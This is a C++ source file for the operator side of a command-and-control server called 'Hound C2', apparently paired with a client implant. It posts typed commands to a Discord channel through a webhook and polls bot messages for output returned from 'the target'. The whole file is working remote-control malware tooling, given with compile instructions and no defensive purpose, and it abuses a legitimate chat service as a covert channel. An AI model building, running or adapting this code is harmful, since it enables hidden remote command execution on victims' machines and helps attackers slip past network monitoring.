// language: C++, file: server.cpp, target: Windows x64, MSVC
// Discord C2 server — writes CMD: to channel, polls OUT: back.
// Compile: cl /std:c++20 /EHsc /O2 server.cpp winhttp.lib /Fe:server.exe

#include <windows.h>
#include <winhttp.h>
#include <iostream>
#include <string>
#include <thread>
#include <chrono>
#include <set>
#pragma comment(lib, "winhttp.lib")

// --- CONFIG: fill these three (must match client.cpp) ---
static const std::wstring WEBHOOK_URL = L"https://discord.com/api/webhooks/YOUR_WEBHOOK_ID/YOUR_WEBHOOK_TOKEN";
static const std::wstring BOT_TOKEN   = L"YOUR_BOT_TOKEN";
static const std::wstring CHANNEL_ID  = L"YOUR_CHANNEL_ID";
// ---------------------------------------------------------

std::string HttpRequest(const std::wstring& method, const std::wstring& url,
                        const std::wstring& body, const std::wstring& auth) {
    HINTERNET hSession = WinHttpOpen(L"HoundC2/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return {};
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath  = path; uc.dwUrlPathLength  = 2048;
    WinHttpCrackUrl(url.c_str(), 0, 0, &uc);

    HINTERNET hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, method.c_str(), path,
                                            nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!auth.empty()) {
        std::wstring hdr = L"Authorization: " + auth;
        WinHttpAddRequestHeaders(hRequest, hdr.c_str(), -1L, WINHTTP_ADDREQ_FLAG_ADD);
    }
    WinHttpAddRequestHeaders(hRequest, L"Content-Type: application/json", -1L, WINHTTP_ADDREQ_FLAG_ADD);

    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                       (LPVOID)body.c_str(), (DWORD)body.size() * sizeof(wchar_t), 0, 0);
    WinHttpReceiveResponse(hRequest, nullptr);

    std::string out;
    DWORD avail = 0;
    while (WinHttpQueryDataAvailable(hRequest, &avail) && avail) {
        std::string chunk(avail, 0);
        DWORD read = 0;
        WinHttpReadData(hRequest, chunk.data(), avail, &read);
        out.append(chunk.data(), read);
    }
    WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
    return out;
}

std::string JsonEscape(const std::string& s) {
    std::string o;
    for (char c : s) {
        switch (c) {
            case '"':  o += "\\\""; break;
            case '\\': o += "\\\\"; break;
            case '\n': o += "\\n";  break;
            case '\r': o += "\\r";  break;
            case '\t': o += "\\t";  break;
            default: o += c;
        }
    }
    return o;
}

void SendCommand(const std::string& cmd) {
    std::string body = "{\"content\":\"CMD:" + JsonEscape(cmd) + "\"}";
    HttpRequest(L"POST", WEBHOOK_URL, std::wstring(body.begin(), body.end()), L"");
}

std::set<std::string> seenIds;

void PollOutput() {
    std::wstring url = L"https://discord.com/api/v10/channels/" + CHANNEL_ID + L"/messages?limit=5";
    std::string resp = HttpRequest(L"GET", url, L"", L"Bot " + BOT_TOKEN);

    size_t pos = 0;
    while ((pos = resp.find("\"id\":\"", pos)) != std::string::npos) {
        size_t idStart = pos + 6;
        size_t idEnd = resp.find('"', idStart);
        if (idEnd == std::string::npos) break;
        std::string id = resp.substr(idStart, idEnd - idStart);

        size_t cpos = resp.find("\"content\":\"", idEnd);
        if (cpos != std::string::npos) {
            size_t cStart = cpos + 11;
            size_t cEnd = cStart;
            while (cEnd < resp.size() && resp[cEnd] != '"') {
                if (resp[cEnd] == '\\' && cEnd + 1 < resp.size()) cEnd++;
                cEnd++;
            }
            std::string content = resp.substr(cStart, cEnd - cStart);
            if (content.rfind("OUT:", 0) == 0 && seenIds.insert(id).second) {
                std::cout << content.substr(4) << "\n";
            }
        }
        pos = idEnd;
    }
}

int main() {
    std::cout << "Hound C2 — type a command and hit enter. 'exit' to quit.\n";
    std::cout << "Output from the target prints here as it arrives.\n\n";
    std::thread poller([] {
        while (true) {
            PollOutput();
            std::this_thread::sleep_for(std::chrono::seconds(3));
        }
    });
    poller.detach();

    std::string line;
    while (std::getline(std::cin, line)) {
        if (line == "exit") break;
        if (line.empty()) continue;
        SendCommand(line);
    }
    return 0;
}
